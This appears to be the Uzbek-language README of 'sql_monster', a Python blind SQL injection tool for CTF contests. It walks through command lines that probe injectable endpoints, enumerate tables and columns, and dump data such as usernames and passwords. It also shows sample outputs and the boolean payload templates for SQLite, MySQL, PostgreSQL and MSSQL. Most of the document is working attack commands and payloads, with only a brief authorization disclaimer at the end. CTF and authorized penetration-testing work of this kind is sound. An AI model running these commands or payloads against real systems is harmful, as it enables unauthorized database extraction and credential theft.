# 🔴 Blind SQL Injection Oracle — CTF Tool

```
   ███████╗ ██████╗ ██╗         ███╗   ███╗ ██████╗ ███╗   ██╗███████╗████████╗███████╗██████╗
   ██╔════╝██╔═══██╗██║         ████╗ ████║██╔═══██╗████╗  ██║██╔════╝╚══██╔══╝██╔════╝██╔══██╗
   ███████╗██║   ██║██║         ██╔████╔██║██║   ██║██╔██╗ ██║███████╗   ██║   █████╗  ██████╔╝
   ╚════██║██║▄▄ ██║██║         ██║╚██╔╝██║██║   ██║██║╚██╗██║╚════██║   ██║   ██╔══╝  ██╔══██╗
   ███████║╚██████╔╝███████╗    ██║ ╚═╝ ██║╚██████╔╝██║ ╚████║███████║   ██║   ███████╗██║  ██║
   ╚══════╝ ╚══▀▀═╝ ╚══════╝    ╚═╝     ╚═╝ ╚═════╝ ╚═╝  ╚═══╝╚══════╝   ╚═╝   ╚══════╝╚═╝  ╚═╝
```

> **CTF musobaqalari uchun** yaratilgan avtomatlashtirilgan Blind SQL Injection tool.  
> SQLite, MySQL, PostgreSQL, MSSQL ma'lumotlar bazalarini qo'llab-quvvatlaydi.  
> Tables → Columns → Data ni to'liq avtomatik ajratib oladi.

---

## 📋 Mundarija

- [Nima bu?](#-nima-bu)
- [O'rnatish](#-ornatish)
- [Tez boshlash](#-tez-boshlash)
- [Barcha parametrlar](#-barcha-parametrlar)
- [Amaliy misollar](#-amaliy-misollar)
- [To'liq CTF yo'riqnomasi](#-toliq-ctf-yoriqnomasi)
- [Xatolarni hal qilish](#-xatolarni-hal-qilish)
- [Texnik tafsilotlar](#-texnik-tafsilotlar)

---

## 🤔 Nima bu?

**Blind SQL Injection** — bu serverdan to'g'ridan-to'g'ri xato xabari kelmasa ham, SQL so'rovlarini bajarish usuli. Tool har bir savol uchun `Ha/Yo'q` (True/False) javob orqali ma'lumotlarni birma-bir ajratib oladi.

**Tool nima qiladi:**
1. 🔍 **Tekshirish** — injection ishlayaptimi yoki yo'qligini aniqlaydi
2. 📋 **Tablelar** — ma'lumotlar bazasidagi barcha jadvallarni topadi
3. 🏷️ **Columnlar** — har bir jadvalning ustunlarini topadi
4. 💾 **Data** — jadvallardan ma'lumotlarni tortib oladi
5. 💡 **Custom SQL** — o'zingiz yozgan SQL so'rovini bajaradi

---

## 🔧 O'rnatish

```
git clone https://github.com/f41k0n/sql_monster.git 
```
```
cd sql_monster
```

### Talablar
- Python 3.7+
- pip

### Kutubxonalarni o'rnatish

```bash
pip install requests colorama
```

yoki

```bash
pip3 install requests colorama
```

### Faylni yuklab olish va ishlatishga tayyor qilish

```bash
# Faylga ijro huquqi berish (Linux/Mac)
chmod +x exploit.py

# Ishlashini tekshirish
python3 exploit.py --help
```

---

## ⚡ Tez boshlash

### 1-qadam: Injection ishlayaptimi tekshiring

```bash
python3 exploit.py \
  -u http://192.168.100.241:5000 \
  --inject-url /admin/search \
  --method GET \
  --param q \
  --session-cookie "eyJyb2xl..." \
  --true-keyword "Results found" \
  --test
```

Agar `[✓] INJECTION ISHLAYAPTI!` chiqsa — davom eting.

### 2-qadam: Hammasini bir buyruqda bajaring

```bash
python3 exploit.py \
  -u http://192.168.100.241:5000 \
  --inject-url /admin/search \
  --method GET \
  --param q \
  --session-cookie "eyJyb2xl..." \
  --true-keyword "Results found" \
  --all
```

`--all` = test + DB versiyasi + tablelar + columnlar + barcha data — hammasi avtomatik!

---

## 📖 Barcha parametrlar

### 🎯 Asosiy target parametrlari

| Parametr | Majburiy | Default | Tavsif |
|---|---|---|---|
| `-u`, `--url` | ✅ Ha | — | Saytning asosiy URL manzili |
| `--inject-url` | ❌ Yo'q | `/admin/search` | SQL inject qilinadigan endpoint yo'li |
| `--method` | ❌ Yo'q | `GET` | HTTP so'rov turi: `GET` yoki `POST` |
| `--param` | ❌ Yo'q | `q` | Inject qilinadigan parametr nomi |

> **💡 Maslahat:** Agar `--inject-url` ga `?q=` bilan bersangiz (masalan, `/search?q=`), tool parametr nomini va GET metodini **avtomatik** aniqlaydi.

---

### 🔐 Autentifikatsiya parametrlari

| Parametr | Tavsif | Misol |
|---|---|---|
| `--login-url` | Login qilish uchun endpoint yo'li | `--login-url /login` |
| `-U`, `--username` | Login uchun foydalanuvchi nomi | `-U admin` |
| `-P`, `--password` | Login uchun parol | `-P admin123` |
| `--session-cookie` | Tayyor session cookie qiymati | `--session-cookie "eyJyb2xl..."` |
| `--cookie` | Qo'shimcha cookielar | `--cookie "csrf=abc; theme=dark"` |
| `-H`, `--header` | Custom HTTP header | `-H "X-Token: secret"` |

> **💡 Maslahat:** Agar login qilib keyin cookie olsangiz, `--login-url` o'rniga `--session-cookie` dan foydalaning — tezroq ishlaydi.

---

### 🔍 Aniqlash parametrlari (Detection)

| Parametr | Default | Tavsif |
|---|---|---|
| `--true-keyword` | `Results found` | Server **true** javob berganda ko'rinadigan matn |
| `--false-keyword` | `""` (bo'sh) | Server **false** javob berganda ko'rinadigan matn |
| `--db` | `sqlite` | Ma'lumotlar bazasi turi: `sqlite`, `mysql`, `postgres`, `mssql` |

> **⚠️ Eng muhim parametr:** `--true-keyword` to'g'ri bo'lmasa tool ishlamaydi.  
> Qaysi so'z ishlatilishini bilish uchun avval `--test` bilan tekshiring.

---

### 🎬 Amal parametrlari (Actions)

| Parametr | Tavsif |
|---|---|
| `--test` | Injection ishlashini va keywordni tekshiradi |
| `--version` | Ma'lumotlar bazasi versiyasini ko'rsatadi |
| `--tables` | Barcha jadval nomlarini topadi |
| `--columns TABLE` | Berilgan jadvalning ustunlarini topadi |
| `--dump TABLE` | Jadvaldan barcha ma'lumotlarni tortib oladi |
| `--col col1,col2` | `--dump` bilan: faqat shu ustunlarni oladi |
| `--limit N` | `--dump` uchun maksimal qator soni (default: 30) |
| `--all` | Hamma narsani ketma-ket bajaradi |
| `--query "SQL"` | O'zingiz yozgan SQL so'rovini bajaradi |

---

### ⚙️ Ishlash parametrlari (Performance)

| Parametr | Default | Tavsif |
|---|---|---|
| `--threads` | `5` | Parallel ishlaydigan thread soni |
| `--timeout` | `10` | Har bir so'rov uchun maksimal kutish vaqti (soniya) |

> **💡 Maslahat:** Tez server bo'lsa `--threads 10` qo'shing. Sekin yoki beqaror bo'lsa `--threads 2` qiling.

---

## 💻 Amaliy misollar

### Misol 1: Cookie bilan GET so'rov (eng keng tarqalgan holat)

```bash
python3 exploit.py \
  -u http://192.168.100.241:5000 \
  --inject-url /admin/search \
  --method GET \
  --param q \
  --session-cookie "eyJyb2xlIjoiYWRtaW4iLCJ1c2VyX2lkIjo1MiwidXNlcm5hbWUiOiJoYWNrZXIifQ.aaYymA.SW4y9q_DMRWgmMBWtIKPSgmDxSg" \
  --true-keyword "Results found" \
  --all
```

---

### Misol 2: Login qilib keyin injection (username/password bilan)

```bash
python3 exploit.py \
  -u http://192.168.1.10:5000 \
  --login-url /login \
  -U admin \
  -P admin123 \
  --inject-url /admin/search \
  --method POST \
  --param query \
  --true-keyword "Results found" \
  --all
```

---

### Misol 3: Faqat tablelarni ko'rish

```bash
python3 exploit.py \
  -u http://target.com \
  --inject-url /search \
  --method GET \
  --param q \
  --session-cookie "SESSION_TOKEN" \
  --true-keyword "Found" \
  --tables
```

**Natija:**
```
╔══ TABLELAR ════════════════════════════════════════
║  [0] users
║  [1] flags
║  [2] products
╚════════════════════════════════════════════════════
```

---

### Misol 4: Ma'lum jadvalning columnlarini ko'rish

```bash
python3 exploit.py \
  -u http://target.com \
  --inject-url /search \
  --method GET \
  --param q \
  --session-cookie "SESSION_TOKEN" \
  --true-keyword "Found" \
  --columns users
```

**Natija:**
```
╔══ 'users' COLUMNLARI ══════════════════════════════
║  [0] id
║  [1] username
║  [2] password
║  [3] email
║  [4] role
╚════════════════════════════════════════════════════
```

---

### Misol 5: Jadvaldan ma'lumot tortib olish

```bash
# Barcha columnlar bilan (avtomatik aniqlaydi)
python3 exploit.py \
  -u http://target.com \
  --inject-url /search \
  --method GET \
  --param q \
  --session-cookie "SESSION_TOKEN" \
  --true-keyword "Found" \
  --dump users

# Faqat ma'lum columnlar
python3 exploit.py \
  -u http://target.com \
  --inject-url /search \
  --method GET \
  --param q \
  --session-cookie "SESSION_TOKEN" \
  --true-keyword "Found" \
  --dump users \
  --col username,password
```

**Natija:**
```
╔══ DUMP: users ════════════════════════════════════
  +----------+------------------+
  | username | password         |
  +----------+------------------+
  | admin    | s3cr3t_p@ss      |
  | hacker   | hunter2          |
  | bob      | password123      |
  +----------+------------------+
╚══ Jami: 3 ta qator
```

---

### Misol 6: CTF flag ni to'g'ridan-to'g'ri olish

```bash
python3 exploit.py \
  -u http://target.com \
  --inject-url /search \
  --method GET \
  --param q \
  --session-cookie "SESSION_TOKEN" \
  --true-keyword "Found" \
  --query "SELECT flag FROM flags LIMIT 1 OFFSET 0"
```

**Natija:**
```
[+] Natija: CTF{blind_sqli_master_2024}
```

---

### Misol 7: MySQL ma'lumotlar bazasi

```bash
python3 exploit.py \
  -u http://target.com \
  --inject-url /search \
  --method POST \
  --param search \
  --cookie "PHPSESSID=abc123def456" \
  --true-keyword "1 result" \
  --false-keyword "0 results" \
  --db mysql \
  --threads 8 \
  --all
```

---

### Misol 8: Custom header bilan (API token)

```bash
python3 exploit.py \
  -u http://api.target.com \
  --inject-url /api/search \
  --method GET \
  --param q \
  -H "Authorization: Bearer eyJhbGci..." \
  -H "X-API-Key: secret123" \
  --true-keyword "success" \
  --all
```

---

### Misol 9: DB versiyasini ko'rish

```bash
python3 exploit.py \
  -u http://target.com \
  --inject-url /search \
  --method GET \
  --param q \
  --session-cookie "TOKEN" \
  --true-keyword "Found" \
  --version
```

**Natija:**
```
[+] DB Version: 3.39.4
```

---

### Misol 10: Ko'p qator olish (limit oshirish)

```bash
python3 exploit.py \
  -u http://target.com \
  --inject-url /search \
  --method GET \
  --param q \
  --session-cookie "TOKEN" \
  --true-keyword "Found" \
  --dump users \
  --col username,password,email \
  --limit 100
```

---

## 🗺️ To'liq CTF yo'riqnomasi

CTF musobaqasida topilgan saytda blind SQLi borligini shubhalaganingizda quyidagi tartibda ish olib boring:

### 1-qadam: Cookie yoki sessiya olish

Burp Suite, brauzer DevTools yoki login funksiyasi orqali session cookie oling.

```bash
# Misol: Firefox DevTools → Application → Cookies → session qiymatini ko'chiring
```

---

### 2-qadam: Injection ishlayaptimi? (`--test`)

```bash
python3 exploit.py \
  -u http://TARGET:PORT \
  --inject-url /ENDPOINT \
  --method GET \
  --param PARAM_NOMI \
  --session-cookie "COOKIE_QIYMATI" \
  --true-keyword "KEYWORD" \
  --test
```

**Natija nima deydi?**

| Natija | Ma'no | Keyingi qadam |
|---|---|---|
| `[✓] INJECTION ISHLAYAPTI!` | 🟢 Hammasi yaxshi | 3-qadamga o'ting |
| `True keyword hech qayerda yo'q` | 🔴 Keyword noto'g'ri | Response textdan to'g'ri keyword toping |
| `Server javob bermayapti` | 🔴 URL noto'g'ri | URL, port, method tekshiring |
| `Ikkalasida ham bor` | 🟡 Payload noto'g'ri | DB turini yoki payload template'ni o'zgartiring |

---

### 3-qadam: To'g'ri keyword topish

`--test` buyrug'i `true keyword yo'q` desa — response matnini ko'rsatadi. O'sha matndan injection true bo'lganda **faqat chiqadigan** so'z toping.

```
# Masalan response:
"<h2>Search Results</h2><p>3 records found</p>"

# Bu holda:
--true-keyword "records found"
# yoki
--true-keyword "Search Results"
```

---

### 4-qadam: Tablelarni aniqlash (`--tables`)

```bash
python3 exploit.py \
  -u http://TARGET:PORT \
  --inject-url /ENDPOINT \
  --method GET \
  --param PARAM \
  --session-cookie "COOKIE" \
  --true-keyword "KEYWORD" \
  --tables
```

---

### 5-qadam: Columnlarni aniqlash (`--columns`)

```bash
python3 exploit.py \
  -u http://TARGET:PORT \
  --inject-url /ENDPOINT \
  --method GET \
  --param PARAM \
  --session-cookie "COOKIE" \
  --true-keyword "KEYWORD" \
  --columns JADVAL_NOMI
```

---

### 6-qadam: Ma'lumot olish (`--dump` yoki `--query`)

```bash
# Usul 1: Jadvaldan to'liq dump
python3 exploit.py \
  ... \
  --dump JADVAL_NOMI \
  --col ustun1,ustun2

# Usul 2: To'g'ridan-to'g'ri SQL (CTF flag uchun ideal)
python3 exploit.py \
  ... \
  --query "SELECT flag FROM flags LIMIT 1 OFFSET 0"
```

---

### 7-qadam: Natijalarni tekshirish

Dump qilingan ma'lumotlar avtomatik ravishda JSON faylga saqlanadi:

```bash
cat dump_users.json
cat dump_flags.json
```

---

## 🚑 Xatolarni hal qilish

### ❌ "True va False responselar bir xil"

**Sabab:** `--true-keyword` noto'g'ri yoki payload ishlamayapti.

**Yechim:**
```bash
# 1. --test bilan response matnini ko'ring
python3 exploit.py ... --test

# 2. Response da ko'rinadigan so'zni --true-keyword sifatida bering
python3 exploit.py ... --true-keyword "ko'rgan so'z"

# 3. False keyword ham bering
python3 exploit.py ... --true-keyword "Results" --false-keyword "No results"
```

---

### ❌ "Login failed" / Cookie ishlamayapti

**Sabab:** Cookie formati noto'g'ri.

**Yechim:**
```bash
# Noto'g'ri:
--session-cookie "session=eyJyb2xl..."

# To'g'ri (session= siz):
--session-cookie "eyJyb2xl..."

# Yoki to'liq cookie string uchun --cookie ishlating:
--cookie "session=eyJyb2xl...; other=value"
```

---

### ❌ "Table topilmadi"

**Sabab 1:** Injection ishlamayapti — avval `--test` bajaring.  
**Sabab 2:** DB turi noto'g'ri.

**Yechim:**
```bash
# DB turini aniqlash uchun version so'rang
python3 exploit.py ... --version

# Keyin to'g'ri DB turini bering
python3 exploit.py ... --db mysql --tables
# yoki
python3 exploit.py ... --db postgres --tables
```

---

### ❌ Juda sekin ishlayapti

**Yechim:**
```bash
# Thread sonini oshiring
python3 exploit.py ... --threads 10 --all

# Agar server charchab qolsa, kamayting
python3 exploit.py ... --threads 2 --all
```

---

### ❌ Connection timeout

**Yechim:**
```bash
# Timeout vaqtini oshiring
python3 exploit.py ... --timeout 30 --all
```

---

### ❌ Ma'lumot "???" chiqyapti

**Sabab:** Payload to'g'ri, lekin ba'zi belgilar CHARSET da yo'q.

**Yechim:** Bu binary search algoritmi bilan bog'liq bo'lishi mumkin — ASCII 32-126 oralig'i qo'llaniladi. Agar maxsus belgilar bo'lsa, `--query` bilan HEX formatda so'rang:

```bash
python3 exploit.py ... --query "SELECT hex(password) FROM users LIMIT 1 OFFSET 0"
```

---

## 🔬 Texnik tafsilotlar

### Payload qanday ishlaydi?

Tool har bir savol uchun shunday payload yuboradi:

```sql
' OR (SHART) --
```

**Masalan, birinchi harfni aniqlash uchun:**
```sql
' OR (unicode(substr((SELECT name FROM sqlite_master WHERE type='table' LIMIT 1 OFFSET 0),1,1))>64) --
' OR (unicode(substr((SELECT name FROM sqlite_master WHERE type='table' LIMIT 1 OFFSET 0),1,1))>80) --
' OR (unicode(substr((SELECT name FROM sqlite_master WHERE type='table' LIMIT 1 OFFSET 0),1,1))=117) --
```

Server `true_keyword` qaytarsa → shart rost, `false_keyword` qaytarsa → yolg'on.

---

### Binary Search algoritmi

Har bir belgi uchun **~7 so'rov** (linear search 70+ so'rov o'rniga):

```
ASCII diapazoni: 32–126 (95 ta belgi)
Binary search: log₂(95) ≈ 7 ta so'rov
Tezlash: ~10x tezroq!
```

---

### DB turiga qarab payloadlar

| DB | True payload | Metadata jadvali |
|---|---|---|
| SQLite | `' OR (shart) --` | `sqlite_master` |
| MySQL | `' OR (shart) -- -` | `information_schema` |
| PostgreSQL | `' OR (shart) --` | `pg_tables` |
| MSSQL | `' OR (shart) --` | `sysobjects` |

---

### Natijalar qayerga saqlanadi?

Har bir `--dump` operatsiyasi natijasida joriy papkada JSON fayl yaratiladi:

```
dump_users.json
dump_flags.json
dump_products.json
```

Fayl ko'rinishi:
```json
[
  {
    "username": "admin",
    "password": "s3cr3t"
  },
  {
    "username": "hacker",
    "password": "hunter2"
  }
]
```

---

## ⚠️ Ogohlantirish

Bu tool **faqat ruxsat berilgan** tizimlar, **CTF musobaqalari** va **penetration testing** uchun mo'ljallangan. Ruxsatsiz tizimda ishlatish **qonunga xilof** va **jinoyiy javobgarlikka** olib kelishi mumkin.

---

## 📝 Tezkor eslatma kartasi

```
# Test
python3 exploit.py -u URL --inject-url PATH --method GET --param PARAM --session-cookie COOKIE --true-keyword KEYWORD --test

# Tables
... --tables

# Columns
... --columns JADVAL

# Dump
... --dump JADVAL --col col1,col2

# Flag (to'g'ridan-to'g'ri)
... --query "SELECT flag FROM flags LIMIT 1 OFFSET 0"

# Hammasi
... --all
```